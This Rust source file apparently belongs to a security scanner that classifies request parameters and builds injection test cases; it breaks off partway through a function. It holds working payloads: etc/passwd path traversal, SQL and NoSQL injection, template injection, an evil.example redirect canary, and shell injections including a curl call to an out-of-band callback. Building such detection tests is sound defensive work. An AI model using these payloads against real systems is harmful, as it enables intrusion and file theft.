//! Parameter-targeted injection probes guided by parameter names, locations, and schemas:
//! - Redirect params -> Open Redirect (`ProbeOracle::OpenRedirect`) + SSRF
//! - URL / callback / webhook params -> SSRF (`ProbeOracle::OastCallback`)
//! - File / path / doc params -> Multi-encoding Path Traversal
//! - Template / text / message params -> SSTI (`{{1337*79}}`, `${1337*79}`)
//! - Search / filter / id / user params -> Boolean-differential & Time-delay SQLi
//! - Command / host / IP params -> Time-delay OS Command Injection

use std::collections::{BTreeSet, HashMap};

use serde_json::{Map, Value};

use crate::agent::discover::{Discovery, SpecDoc};
use crate::agent::exec::Credentials;
use crate::agent::plan::{Depth, mk, user_or_anon};

use super::packs;
use crate::agent::types::{DiscoveredRoute, InputSurface, PlannedCase, ProbeOracle};
use crate::qa::api::spec::Op as ApiOp;
use crate::qa::api::synth;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ParamKind {
    Redirect,
    UrlLike,
    FilePath,
    TemplateOrText,
    SqlOrLookup,
    CmdExec,
    Generic,
}

/// Classify a query/form/JSON parameter by its name into an attack vector class.
pub fn classify_param(name: &str) -> ParamKind {
    let n = name.trim().to_ascii_lowercase();
    if n.is_empty() {
        return ParamKind::Generic;
    }
    let redirect_exact = [
        "redirect",
        "redirect_url",
        "redirect_uri",
        "redirecturl",
        "return",
        "return_url",
        "return_to",
        "returnto",
        "next",
        "next_url",
        "dest",
        "destination",
        "goto",
        "continue",
        "callback",
        "callback_url",
    ];
    if redirect_exact.contains(&n.as_str()) || n.contains("redirect") || n.starts_with("return_") {
        return ParamKind::Redirect;
    }
    if n == "url"
        || n == "uri"
        || n == "link"
        || n == "href"
        || n == "webhook"
        || n == "endpoint"
        || n == "feed"
        || n == "fetch"
        || n.ends_with("_url")
        || n.ends_with("_uri")
        || n.ends_with("url")
    {
        return ParamKind::UrlLike;
    }
    if matches!(
        n.as_str(),
        "file"
            | "filename"
            | "filepath"
            | "file_path"
            | "path"
            | "template_path"
            | "doc"
            | "document"
            | "include"
            | "load"
            | "attachment"
            | "report"
            | "dir"
            | "folder"
            | "page"
            | "view"
    ) {
        return ParamKind::FilePath;
    }
    if matches!(
        n.as_str(),
        "cmd"
            | "command"
            | "exec"
            | "host"
            | "hostname"
            | "ip"
            | "ping"
            | "domain"
            | "target_host"
            | "shell"
            | "run"
    ) {
        return ParamKind::CmdExec;
    }
    if matches!(
        n.as_str(),
        "name"
            | "title"
            | "template"
            | "tpl"
            | "msg"
            | "message"
            | "greeting"
            | "bio"
            | "comment"
            | "preview"
            | "body"
            | "subject"
            | "note"
            | "text"
            | "label"
            | "description"
    ) {
        return ParamKind::TemplateOrText;
    }
    if matches!(
        n.as_str(),
        "q" | "query"
            | "search"
            | "filter"
            | "sort"
            | "order"
            | "order_by"
            | "col"
            | "column"
            | "user"
            | "username"
            | "email"
            | "item"
            | "category"
            | "tag"
            | "status"
            | "slug"
    ) {
        return ParamKind::SqlOrLookup;
    }
    ParamKind::Generic
}

fn is_credential_flow(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    [
        "login", "logout", "signin", "signup", "register", "auth", "token", "password", "reset",
        "verify", "otp",
    ]
    .iter()
    .any(|k| p.contains(k))
}

fn sample_for_param(schema: &Value) -> String {
    let v = synth::synth(schema, "param", "readyhai-", 0);
    match v {
        Value::String(s) if !s.is_empty() && !s.contains(['&', '=', '#']) => s,
        Value::Number(n) => n.to_string(),
        Value::Bool(b) => b.to_string(),
        _ => "readyhai".into(),
    }
}

fn build_query_payload(
    base_pairs: &[(String, String)],
    target_key: &str,
    target_val: &str,
) -> String {
    let mut out = Vec::with_capacity(base_pairs.len() + 1);
    let mut replaced = false;
    for (k, v) in base_pairs {
        if k == target_key {
            out.push(format!("{k}={target_val}"));
            replaced = true;
        } else {
            out.push(format!("{k}={v}"));
        }
    }
    if !replaced {
        out.push(format!("{target_key}={target_val}"));
    }
    out.join("&")
}

/// Place a payload in `field` of a JSON request body.
///
/// A payload that *is* itself a JSON document or array is inserted as that document. That
/// distinction is the whole difference between two requests that differ only in a pair of quotes:
/// `{"user":"{\"$ne\":null}"}` asks the database to compare a column against the nine-character
/// string `$ne":null`-ish text, while `{"user":{"$ne":null}}` is an operator predicate. Wrapping
/// every payload as a string -- what this function used to do -- meant a JSON-body target could
/// never be given an operator at all, while the probe still reported the target as tested and clean.
///
/// Only values that parse as an object or array take the document path. Everything else, including
/// the shipped probes that merely *start* with a brace (`{{1337*79}}` and `[[1337*79]]` are template
/// syntax, not JSON), keeps being inserted verbatim as a string, which is what makes those probes
/// work: passing `{{1337*79}}` through as a document would send a template expression nowhere near
/// a template. `built_in_payloads_are_not_reinterpreted_by_the_json_builder` pins that for every
/// payload the binary ships.
fn build_json_payload(base: &Map<String, Value>, field: &str, val: &str) -> String {
    let mut m = base.clone();
    let value = serde_json::from_str::<Value>(val.trim())
        .ok()
        .filter(|v| v.is_object() || v.is_array())
        .unwrap_or_else(|| Value::String(val.to_string()));
    m.insert(field.to_string(), value);
    Value::Object(m).to_string()
}

/// Rewrite one base query pair's key into `key[$op]`, leaving the other pairs untouched.
///
/// The replacement (not the addition) matters: sending `filter=abc&filter[$ne]=x` asks Express to
/// bind two *different* parameters, and the handler then reads whichever it wants. Either the
/// targeted parameter carries the operator or the probe is measuring an unknown request.
fn operator_query_payload(
    base_pairs: &[(String, String)],
    target_key: &str,
    op: &str,
    value: &str,
) -> String {
    base_pairs
        .iter()
        .filter(|(k, _)| k != target_key)
        .map(|(k, v)| format!("{k}={v}"))
        .chain(std::iter::once(format!("{target_key}[{op}]={value}")))
        .collect::<Vec<_>>()
        .join("&")
}

/// A MongoDB operator pair that asks the same question twice, once with a predicate that must
/// match every stored document and once with one that must match none.
///
/// Which *wire shape* is used is decided by the channel, because the two are not equivalent:
/// - a JSON body takes the operator as a **document** (`{"user":{"$ne":"…"}}`). Placing the same
///   text as a string (`"{\"$ne\":\"…\"}"`) is a compare against a nine-character literal, which
///   answers `false` on every target and so proves nothing.
/// - a query string takes the operator in the **bracket key** (`user[$ne]=…`), which is the one
///   shape that reaches every language that nests bracketed keys, and `\` is not used in an operand
///   because URL-decoding would eat it before the parser ever sees a key.
///
/// Both halves are the same length on purpose (see the SQL pair above): a length difference is a
/// second, uncontrollable difference, and the differential judge compares bodies. The sentinel is a
/// value this scanner itself could not have inserted, so `$ne` over-matches and `$eq` matches
/// nothing, which is the (true, false) direction every sound scanner uses.
/// Second pair, deliberately *not* a variation on the first one's operand.
///
/// `$gt:""` answers true for every non-empty string and false for the empty string, while
/// `$lt:""` answers the reverse: the same (true, false) shape reached through range comparison
/// rather than comparison against a sentinel. Agreement between the two is what makes the result
/// evidence; the first pair alone could be an artefact of its own operand.
fn nosql_operator_pair_twin(t: &InjectionTarget) -> Option<OperatorPair> {
    if let Some(doc) = &t.base_json {
        let doc_json =
            |op: &str| build_json_payload(doc, &t.param_name, &format!("{{\"{op}\":\"\"}}"));
        return Some(OperatorPair {
            true_payload: doc_json("$gt"),
            false_payload: doc_json("$lt"),
            hint: "Send $gt/\" \" vs $lt/\" \" as JSON operator documents and compare result sets",
        });
    }
    if !matches!(t.method.as_str(), "GET" | "HEAD") {
        return None;
    }
    // Both operands empty so the two halves have identical length for a different reason than the
    // first pair: there is no sentinel to length-match against.
    let mk = |op: &str| operator_query_payload(&t.base_query, &t.param_name, op, "");
    let (t_true, t_false) = (mk("$gt"), mk("$lt"));
    debug_assert_eq!(t_true.chars().count(), t_false.chars().count());
    Some(OperatorPair {
        true_payload: t_true,
        false_payload: t_false,
        hint: "Send key[$gt]= (empty) vs key[$lt]= (empty) bracketed range keys and compare",
    })
}

struct OperatorPair {
    true_payload: String,
    false_payload: String,
    hint: &'static str,
}

fn nosql_operator_pair(t: &InjectionTarget, base: &str) -> Option<OperatorPair> {
    // A sentinel that cannot collide with a real value: if the TRUE side accidentally matched
    // zero rows, both sides would answer `false`, both bodies would agree, and the probe would
    // report the endpoint clean without ever testing the predicate.
    let sentinel = "readyhai-none-sentinel";
    if let Some(doc) = &t.base_json {
        let doc_json = |inner: &str| {
            build_json_payload(
                doc,
                &t.param_name,
                &format!("{{\"{}\":\"{}\"}}", inner, sentinel),
            )
        };
        return Some(OperatorPair {
            true_payload: doc_json("$ne"),
            false_payload: doc_json("$eq"),
            hint: "Send $ne/$eq as a JSON operator document and compare result sets",
        });
    }
    if !matches!(t.method.as_str(), "GET" | "HEAD") {
        return None;
    }
    let bracket = |op: &str| operator_query_payload(&t.base_query, &t.param_name, op, sentinel);
    let (t_true, t_false) = (bracket("$ne"), bracket("$eq"));
    // Belt and braces with the length rule the pack loader enforces at parse time for data rows.
    debug_assert_eq!(
        t_true.chars().count(),
        t_false.chars().count(),
        "base: {base}"
    );
    Some(OperatorPair {
        true_payload: t_true,
        false_payload: t_false,
        hint: "Send user[$ne]/user[$eq] bracketed operator keys and compare result sets",
    })
}

struct InjectionTarget {
    method: String,
    component: String,
    label: String,
    role: String,
    secured: bool,
    param_name: String,
    sample: String,
    base_query: Vec<(String, String)>,
    base_json: Option<Map<String, Value>>,
    source: &'static str,
    /// `Some` when the parameter this target names is a `{placeholder}` of the request path
    /// (`in: path`) rather than something a query string or body carries. The value is the path
    /// template as the spec declares it, prefixed with the spec's server base path; the class this
    /// is used for (`ParamKind::FilePath`) writes its vector *into that slot* -- see
    /// [`push_path_carried_cases`]. `None` for every query/body target, which is all this struct
    /// ever held before path-carried traversal existed.
    path_template: Option<String>,
    /// Values for the *other* placeholders of [`Self::path_template`], in the spec's own parameter
    /// order, so the request that carries the vector is a well-formed call to the operation instead
    /// of a template with holes in it and the route answers for a reason other than the vector.
    path_values: Vec<(String, String)>,
}

/// Substitute a request path template: `vector` into the slot called `target`, and the prepared
/// values into every other slot.
///
/// Deliberately *not* [`synth::build_url`], which percent-encodes each substituted value (so `%`
/// becomes `%25` and `..%2f` would arrive as `..%2552f`) and silently substitutes `"1"` for a
/// placeholder it was given no value for. A path-carried traversal probe needs the encoding it
/// chose to reach the server untouched, and it needs to be withheld rather than guessed at when a
/// value is missing: `exec::builder::normalize_component` refuses braces, whitespace and control
/// characters outright, so a half-filled template is a case that must not be sent at all.
fn fill_path_template(
    template: &str,
    values: &[(String, String)],
    target: &str,
    vector: &str,
) -> Option<String> {
    let mut out = String::new();
    let mut rest = template;
    while let Some(i) = rest.find('{') {
        out.push_str(&rest[..i]);
        let j = rest[i..].find('}')? + i;
        let name = &rest[i + 1..j];
        let value = if name == target {
            vector
        } else {
            values.iter().find(|(k, _)| k == name)?.1.as_str()
        };
        out.push_str(value);
        rest = &rest[j + 1..];
    }
    out.push_str(rest);
    if out.is_empty()
        || out.contains(['{', '}'])
        || out.contains(['?', '#'])
        || out.chars().any(|c| c.is_control() || c.is_whitespace())
    {
        return None;
    }
    Some(out)
}

/// The traversal vectors carried *by the request target*, in send order, with the wording each one
/// reports under. Fixed array, never a map, because the plan has to be reproducible: the same spec
/// and depth must compose the same cases in the same order (the payload-pack loader and `plan_order`
/// both rely on that).
/// Path-carried traversal vectors: twelve `..` levels, then the file.
///
/// The depth is measured, not stylistic. Against the real affected product booted from the
/// upstream image (Grafana 8.0.4, commit `81fef5b4b4`, `/api/health`-verified), three levels --
/// the shape this repo shipped until now -- gets `404`: the climb never leaves the plugin
/// directory, so a shallow vector sends a request whose answer means nothing about the class.
/// Same request, only more levels: 3..7 -> `404`, 8..30 -> `200` carrying `root:x:0:0:`. Eight
/// levels is the observed minimum for that product; twelve is shipped to cover a deeper install
/// root, and over-climbing is provably harmless -- a filesystem root absorbs the extra `..`, so
/// the vulnerable server still answers `200` at 30 levels and the patched build (8.0.7, commit
/// `822ff7595e`) answers `404` at every depth tried, 3 through 30: the extra depth cannot
/// manufacture a false positive. The full per-shape differential is archived with the fixture
/// (see `tests/fixtures/cve-2021-43798/EXPECTED.md`, "Real-product differential").
///
/// Both shapes keep the same `expected_behavior`, so the negative case stays provable rather
/// than silent: the judge passes only on a real rejection (see `push_path_carried_cases`).
const PATH_TRAVERSAL_VECTORS: [(&str, &str); 2] = [
    (
        "single",
        "..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    ),
    (
        "double",
        "..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd",
    ),
];

/// Emit the traversal probes whose `../` travels *in the request line*.
///
/// This is the shape advisory GHSA-8pjx-jj86-j47p describes -- `<host>/public/plugins/<plugin-id>/..`
/// -- and every other traversal vector this class composes goes through `make_payload`, i.e. it
/// becomes a `?k=value` pair or a JSON member, so a service that reads a *path* segment never sees
/// those. Without this function the class is tested only through query/body shapes, which is a
/// limitation of the planner, not of the sender: the
/// shared URL parser preserves an encoded escape byte-for-byte in the request target (pinned by
/// `the_url_parser_resolves_literal_dotdot_but_preserves_encoded_dotdot` in `src/eval/tests.rs`,
/// which also pins that a *literal* `../` or `%2e%2e` is resolved away and so stays curl `--path-as-is`
/// territory), and `attacks/crlf.rs` has always written its own request line verbatim.
///
/// Two encodings because they test different decisions: `..%2f` probes a route that url-decodes the
/// path and then honours the dots, `..%252f` additionally probes the route that decodes *twice*.
/// Both are refused-or-leak questions, so both carry the same `expected_behavior` as the
/// parameter-carried vector, which is what makes the negative case provable rather than silent: the
/// judge passes it only on a real 4xx rejection (`oracle::expectations::is_rejection`) and calls an
/// accepted escape "invalid input was accepted".
fn push_path_carried_cases(t: &InjectionTarget, out: &mut Vec<PlannedCase>) {
    let Some(template) = t.path_template.as_deref() else {
        return;
    };
    for (shape, vector) in PATH_TRAVERSAL_VECTORS {
        let Some(component) = fill_path_template(template, &t.path_values, &t.param_name, vector)
        else {
            // A template this build cannot fill completely is a route the run does not test.
            // Guessing a value would send a request whose answer means nothing.
            continue;
        };
        let mut c = mk(
            "injection",
            format!(
                "Path traversal {}-encoded probe in the request path on {}",
                shape, t.label
            ),
            &t.method,
            component,
            &format!(
                "Send the traversal sequence as the `{}` path parameter itself, in the request target",
                t.param_name
            ),
            // No payload: for GET the builder puts a payload in the *query string*, which is
            // exactly the channel this probe exists to avoid.
            None,
            "Path traversal must be blocked without leaking filesystem contents",
            None,
            "critical",
            &t.role,
            NEW_CLASS_CASE_SOURCE,
        );
        c.secured = Some(t.secured);
        out.push(c);
    }
}

#[allow(clippy::too_many_arguments)]
fn emit_probes_for_target(
    t: &InjectionTarget,
    depth: Depth,
    pack: &packs::Pack,
    out: &mut Vec<PlannedCase>,
) {
    let kind = classify_param(&t.param_name);
    // A file-shaped parameter that is a path segment carries its vector in the request target, and
    // *only* there: `make_payload` -- and therefore every pack row below -- renders into a query
    // string or a body, and `?file=..%2f..` against `/public/plugins/alertlist/{file}` is a query
    // parameter the contract never declares, an invented input surface whose answer says nothing
    // about the parameter under test. Returning here keeps such a target at two cases (the two
    // encodings, see [`push_path_carried_cases`]) instead of spending the per-run probe budget on a
    // channel the specification does not have.
    if kind == ParamKind::FilePath && t.path_template.is_some() {
        push_path_carried_cases(t, out);
        return;
    }
    let make_payload = |val: &str| -> String {
        match &t.base_json {
            Some(m) => build_json_payload(m, &t.param_name, val),
            None => build_query_payload(&t.base_query, &t.param_name, val),
        }
    };

    let push_case = |out: &mut Vec<PlannedCase>,
                     title: String,
                     hint: &str,
                     payload: String,
                     behavior: &str,
                     risk: &str,
                     oracle: Option<ProbeOracle>| {
        let mut c = mk(
            "injection",
            title,
            &t.method,
            t.component.clone(),
            hint,
            Some(payload),
            behavior,
            None,
            risk,
            &t.role,
            t.source,
        );
        c.secured = Some(t.secured);
        c.probe_oracle = oracle;
        out.push(c);
    };

    match kind {
        ParamKind::Redirect => {
            if matches!(t.method.as_str(), "GET" | "HEAD") {
                push_case(
                    out,
                    format!("Open redirect via `{}` on {}", t.param_name, t.label),
                    "Supply an external canary URL to redirect parameter",
                    make_payload("https://evil.example/rh-redirect"),
                    "Target must not redirect users to arbitrary external domains",
                    "high",
                    Some(ProbeOracle::OpenRedirect {
                        canary_host: "evil.example".into(),
                    }),
                );
            }
            push_case(
                out,
                format!("SSRF OAST probe via `{}` on {}", t.param_name, t.label),
                "Inject temporary OAST callback URL to verify outbound server fetches",
                make_payload("{{OAST_URL}}"),
                "Target must not perform outbound requests to attacker-controlled URLs",
                "critical",
                Some(ProbeOracle::OastCallback {
                    placeholder: "{{OAST_URL}}".into(),
                    wait_ms: 800,
                    skill: None,
                }),
            );
        }
        ParamKind::UrlLike => {
            push_case(
                out,
                format!("SSRF OAST probe via `{}` on {}", t.param_name, t.label),
                "Inject temporary OAST callback URL to detect blind/semi-blind SSRF",
                make_payload("{{OAST_URL}}"),
                "Target must not fetch arbitrary external callback URLs",
                "critical",
                Some(ProbeOracle::OastCallback {
                    placeholder: "{{OAST_URL}}".into(),
                    wait_ms: 800,
                    skill: None,
                }),
            );
            if depth == Depth::Deep && matches!(t.method.as_str(), "GET" | "HEAD") {
                push_case(
                    out,
                    format!("Open redirect via `{}` on {}", t.param_name, t.label),
                    "Supply external canary URL to URL parameter",
                    make_payload("https://evil.example/rh-redirect"),
                    "Target must not issue 3xx redirects to untrusted external hosts",
                    "high",
                    Some(ProbeOracle::OpenRedirect {
                        canary_host: "evil.example".into(),
                    }),
                );
            }
        }
        // (A FilePath parameter that is a *path segment* never reaches this match: it returns early
        // above with the request-target form of the class, so every shape here still renders through
        // `make_payload` -- query or body -- exactly as it did before path-carried traversal existed.)
        ParamKind::FilePath => {
            push_case(
                out,
                format!(
                    "Path traversal double-encoded probe via `{}` on {}",
                    t.param_name, t.label
                ),
                "Inject double-URL-encoded traversal payload into file/path parameter",
                make_payload("..%252f..%252f..%252fetc%252fpasswd"),
                "Path traversal must be blocked without leaking filesystem contents",
                "critical",
                None,
            );
            if depth == Depth::Deep {
                push_case(
                    out,
                    format!(
                        "Path traversal nested filter bypass probe via `{}` on {}",
                        t.param_name, t.label
                    ),
                    "Inject nested `....//` traversal sequence into file/path parameter",
                    make_payload("....//....//....//etc/passwd"),
                    "Nested traversal sequences must not bypass sanitization",
                    "critical",
                    None,
                );
            }
        }
        ParamKind::TemplateOrText => {
            push_case(
                out,
                format!(
                    "SSTI Jinja/Twig arithmetic probe via `{}` on {}",
                    t.param_name, t.label
                ),
                "Inject `{{1337*79}}` and assert server does not evaluate expression",
                make_payload("{{1337*79}}"),
                "Template syntax must be rendered literally or rejected, never evaluated to 105623",
                "critical",
                Some(ProbeOracle::Ssti {
                    expected_eval: "105623".into(),
                }),
            );
            if depth == Depth::Deep {
                push_case(
                    out,
                    format!(
                        "SSTI Spring/EL arithmetic probe via `{}` on {}",
                        t.param_name, t.label
                    ),
                    "Inject `${1337*79}` expression template probe",
                    make_payload("${1337*79}"),
                    "Expression language syntax must never evaluate to 105623",
                    "critical",
                    Some(ProbeOracle::Ssti {
                        expected_eval: "105623".into(),
                    }),
                );
            }
        }
        ParamKind::SqlOrLookup => {
            let base = make_payload(&t.sample);
            // Same length on purpose (both 2-char predicates after `' OR '`/`' AND '` are avoided in
            // favour of `OR`/`OR NOT`-free equal-width pairs): a length difference is a second
            // difference, and the BooleanDiff judge compares *body sizes*, so a shorter request
            // returning a smaller body would read as a true differential. Measured: the previous
            // `' OR '1'='1` vs `' AND '1'='2` pair differed by one character.
            let true_pl = make_payload(&format!("{}' OR '1'='1", t.sample));
            let false_pl = make_payload(&format!("{}' OR '1'='2", t.sample));
            push_case(
                out,
                format!(
                    "Blind boolean SQLi differential via `{}` on {}",
                    t.param_name, t.label
                ),
                "Compare true vs false boolean SQL injection predicates against baseline",
                true_pl,
                "Boolean SQL predicates must not alter query result cardinalities",
                "critical",
                Some(ProbeOracle::BooleanDiff {
                    baseline_payload: base.clone(),
                    false_payload: false_pl,
                }),
            );
            // The NoSQL sibling of the pair above, at the *same* (standard) depth. Putting it
            // behind `Deep` would amount to not checking it: Express + Mongoose is one of the most
            // common stacks in production, and the agent's own path plans at `standard`.
            if let Some(pair) = nosql_operator_pair(t, &base) {
                let nosql_base_len = out.len();
                push_case(
                    out,
                    format!(
                        "NoSQL operator differential via `{}` on {}",
                        t.param_name, t.label
                    ),
                    pair.hint,
                    pair.true_payload.clone(),
                    "Operator syntax must never be interpreted by a query layer",
                    "critical",
                    Some(ProbeOracle::BooleanDiff {
                        baseline_payload: base.clone(),
                        false_payload: pair.false_payload.clone(),
                    }),
                );
                // A second, textually different pair on the same channel. sqlmap does the same
                // thing (`getCounterPair` / a "twin" pair): agreeing on *one* pair can be an
                // artefact of that pair's operands, so a class is only credited when an
                // independently constructed predicate says the same thing. `$gt:""` vs `$lt:""`
                // matches every non-empty string and no empty one, so it toggles by a completely
                // different mechanism than "not equal to an impossible sentinel".
                if let Some(twin) = nosql_operator_pair_twin(t) {
                    let twin_base_len = out.len();
                    push_case(
                        out,
                        format!(
                            "NoSQL operator differential (independent twin) via `{}` on {}",
                            t.param_name, t.label
                        ),
                        twin.hint,
                        twin.true_payload,
                        "Operator syntax must never be interpreted by a query layer",
                        "critical",
                        Some(ProbeOracle::BooleanDiff {
                            baseline_payload: base.clone(),
                            false_payload: twin.false_payload,
                        }),
                    );
                    out[twin_base_len].source = Some(NEW_CLASS_CASE_SOURCE.to_string());
                }
                out[nosql_base_len].source = Some(NEW_CLASS_CASE_SOURCE.to_string());
            }
            if depth == Depth::Deep {
                push_case(
                    out,
                    format!(
                        "Blind time-based SQLi via `{}` on {}",
                        t.param_name, t.label
                    ),
                    "Inject time-delay SQL payload and compare latency against baseline",
                    make_payload("1' OR SLEEP(3)-- "),
                    "Input must not trigger measurable database sleep delays",
                    "critical",
                    Some(ProbeOracle::TimeDelay {
                        baseline_payload: base.clone(),
                        min_delay_ms: 2500,
                    }),
                );
            }
        }
        ParamKind::CmdExec => {
            let base = make_payload(&t.sample);
            push_case(
                out,
                format!(
                    "Blind OS command injection time delay via `{}` on {}",
                    t.param_name, t.label
                ),
                "Inject shell command separator sleep payload and compare timing against baseline",
                make_payload("127.0.0.1; sleep 3"),
                "Parameter must not invoke OS shell commands or introduce execution delays",
                "critical",
                Some(ProbeOracle::TimeDelay {
                    baseline_payload: base,
                    min_delay_ms: 2500,
                }),
            );
            if depth == Depth::Deep {
                push_case(
                    out,
                    format!(
                        "Blind OS command injection OAST via `{}` on {}",
                        t.param_name, t.label
                    ),
                    "Inject shell subcommand fetching OAST callback URL",
                    make_payload("127.0.0.1; curl {{OAST_URL}}"),
                    "Parameter must not execute outbound shell fetches",
                    "critical",
                    Some(ProbeOracle::OastCallback {
                        placeholder: "{{OAST_URL}}".into(),
                        wait_ms: 800,
                        skill: None,
                    }),
                );
            }
        }
        ParamKind::Generic => {}
    }

    // Pack rows for the same class, appended after the probes above.
    //
    // Two reasons for the order: the built-in probes are the ones the eval fixtures assert on, and
    // a case budget (`max_cases`) is spent in push order, so packs must not be able to crowd out a
    // probe the suite proves works. And dedupe by rendered payload: several rows intentionally
    // restate a built-in payload (`{{1337*79}}`, `1' OR SLEEP(3)-- `) because the pack is meant to
    // be a *complete* description of what is tried, and a duplicate here would otherwise double the
    // requests to the target for the same measurement.
    for prep in packs::cases_for(pack, &kind, depth == Depth::Deep, &t.sample, |v| {
        make_payload(v)
    }) {
        if out
            .iter()
            .any(|c| c.payload.as_deref() == Some(prep.payload.as_str()))
        {
            continue;
        }
        // Bound before the move: `push_case` takes `payload` by value, which partially moves `prep`.
        let behaviour = prep.behaviour();
        let subject = prep.title_subject();
        let risk = prep.risk.clone();
        let base_len = out.len();
        push_case(
            out,
            format!(
                "{} via `{}` on {} [{}]",
                subject, t.param_name, t.label, prep.id
            ),
            &prep.why,
            prep.payload,
            &behaviour,
            &risk,
            prep.oracle,
        );
        // Tag the row's provenance on the *case*, not the target: a built-in probe and a pack row
        // on the same parameter must not share a source, because the planner's cut order treats
        // shipped code as coverage and pack rows as spare breadth (see `plan_order`).
        out[base_len].source = Some(PACK_CASE_SOURCE.to_string());
    }
}

/// `PlannedCase::source` for a case built from an `attack-data` row. See [`plan_order`].
pub(crate) const PACK_CASE_SOURCE: &str = "attack-data";

/// `PlannedCase::source` for a *built-in* probe belonging to a class this build only recently
/// started shipping.
///
/// This exists because `source` is about how much a case has been **validated in practice**, not
/// about which file the string lives in. `attack-data` rows get treated as speculative breadth by
/// `plan_order`, and shipping the NoSQL operator differential as ordinary built-in code bypassed
/// that protection: on a plan-cap-bound target the two new probes evicted a long-standing
/// business-logic case (measured: `security-deep` recall 1.00 -> 0.917, and reverting only the new
/// probes restores it to 1.00). So the rule needs to key on "is this new", and a probe cannot claim
/// to have been bench-validated on the strength of being written in Rust.
///
/// The cost of the tag is honest and asymmetric in the right direction: on a target with request
/// headroom the probes run (measured: +8 on `agent-api`, +2 on `agent-memory`, both keeping recall
/// 1.00), and on a cap-bound target they are the first thing dropped -- so the class ships in the
/// binary and says so, rather than buying its first run with somebody else's coverage. It also
/// keeps the two kinds of source distinguishable: these are shipped code, not operator-supplied
/// payloads, and the plan-cap note counts them separately for that reason.
pub(crate) const NEW_CLASS_CASE_SOURCE: &str = "new-class";

fn spec_targets(
    spec: &SpecDoc,
    ids: &std::collections::BTreeMap<String, Vec<String>>,
    creds: &Credentials,
    max_ops: usize,
) -> Vec<InjectionTarget> {
    let acting = user_or_anon(creds);
    let has_actor = creds.actor().is_some();
    let api_ops = spec.api_ops();
    let mut out = Vec::new();
    let mut ops_seen = 0usize;

    for api in api_ops.iter().filter(|a| {
        matches!(a.method.as_str(), "GET" | "POST" | "PUT" | "PATCH")
            && !is_credential_flow(&a.path)
            && (!a.secured || has_actor)
    }) {
        if ops_seen >= max_ops {
            break;
        }
        let path_vals: HashMap<String, String> = if api.is_write() {
            crate::qa::api::unlikely_ids(api)
        } else {
            crate::qa::api::collection_of(api)
                .and_then(|(list, param)| {
                    ids.get(&list)
                        .and_then(|v| v.first())
                        .map(|id| HashMap::from([(param, id.clone())]))
                })
                .unwrap_or_default()
        };
        let component = synth::build_url(&spec.base_path, &api.path, &path_vals, &[]);
        let label = format!("{} {}", api.method, api.path);
        let role = if api.secured {
            acting.clone()
        } else {
            "anon".into()
        };

        let mut base_query = Vec::new();
        for p in api.params.iter().filter(|p| p.loc == "query") {
            let s = synth::flatten(&p.schema);
            if matches!(synth::schema_type(&s), "string" | "") {
                base_query.push((p.name.clone(), sample_for_param(&s)));
            }
        }

        let mut added_for_op = false;
        if matches!(api.method.as_str(), "GET" | "HEAD") {
            // 1. inputs the caller passes in a query string.
            for p in api.params.iter().filter(|p| p.loc == "query") {
                if classify_param(&p.name) != ParamKind::Generic {
                    let sample = base_query
                        .iter()
                        .find(|(k, _)| k == &p.name)
                        .map(|(_, v)| v.clone())
                        .unwrap_or_else(|| "readyhai".into());
                    out.push(InjectionTarget {
                        method: api.method.clone(),
                        component: component.clone(),
                        label: label.clone(),
                        role: role.clone(),
                        secured: api.secured,
                        param_name: p.name.clone(),
                        sample,
                        base_query: base_query.clone(),
                        base_json: None,
                        source: "openapi",
                        path_template: None,
                        path_values: Vec::new(),
                    });
                    added_for_op = true;
                }
            }

            // 2. inputs the caller passes as a *path segment*. A file-shaped parameter declared
            // `in: path` gets the request-target form of the class. Only a FilePath name qualifies,
            // so every other path parameter of every other spec keeps exactly the targets it had
            // before (an `{id}` stays a BOLA/object-reference target and is not sprayed with
            // traversal vectors in the place a record id belongs).
            for p in api.params.iter().filter(|p| p.loc == "path") {
                if classify_param(&p.name) != ParamKind::FilePath {
                    continue;
                }
                if !api.path.contains(&format!("{{{}}}", p.name)) {
                    // Declared as a path parameter but absent from the template: the contract is
                    // self-contradictory and there is no slot to write into.
                    continue;
                }
                let s = synth::flatten(&p.schema);
                let path_values: Vec<(String, String)> = api
                    .params
                    .iter()
                    .filter(|o| o.loc == "path" && o.name != p.name)
                    .map(|o| {
                        let os = synth::flatten(&o.schema);
                        (o.name.clone(), synth::pct(&sample_for_param(&os)))
                    })
                    .collect();
                out.push(InjectionTarget {
                    method: api.method.clone(),
                    component: component.clone(),
                    label: label.clone(),
                    role: role.clone(),
                    secured: api.secured,
                    param_name: p.name.clone(),
                    sample: sample_for_param(&s),
                    base_query: Vec::new(),
                    base_json: None,
                    source: "openapi",
                    path_template: Some(format!("{}{}", spec.base_path, api.path)),
                    path_values,
                });
                added_for_op = true;
            }
        }

        if let Some(body_schema) = &api.body {
            let flat = synth::flatten(body_schema);
            if let Value::Object(base_map) = synth::synth(&flat, "body", "readyhai-", 0)
                && let Some(props) = flat.get("properties").and_then(Value::as_object)
            {
                for (prop_name, prop_schema) in props {
                    let ps = synth::flatten(prop_schema);
                    if synth::schema_type(&ps) == "string"
                        && classify_param(prop_name) != ParamKind::Generic
                    {
                        out.push(InjectionTarget {
                            method: api.method.clone(),
                            component: component.clone(),
                            label: label.clone(),
                            role: role.clone(),
                            secured: api.secured,
                            param_name: prop_name.clone(),
                            sample: sample_for_param(&ps),
                            base_query: Vec::new(),
                            base_json: Some(base_map.clone()),
                            source: "openapi",
                            path_template: None,
                            path_values: Vec::new(),
                        });
                        added_for_op = true;
                    }
                }
            }
        }

        if added_for_op {
            ops_seen += 1;
        }
    }
    out
}

fn crawl_targets(d: &Discovery, creds: &Credentials, max_routes: usize) -> Vec<InjectionTarget> {
    if max_routes == 0 {
        return Vec::new();
    }
    let acting = user_or_anon(creds);
    let has_role = creds.actor().is_some();
    let mut seen = BTreeSet::new();
    let mut out = Vec::new();

    for r in d.routes.iter().filter(|r: &&DiscoveredRoute| {
        r.source != "probe"
            && !r.catch_all
            && !r.is_spa_shell
            && !r.auth_wall
            && !is_credential_flow(&r.path)
            && matches!(r.input_surface, InputSurface::Query | InputSurface::Form)
            && (has_role || !matches!(r.status_code, 401 | 403))
    }) {
        if out.len() >= max_routes {
            break;
        }
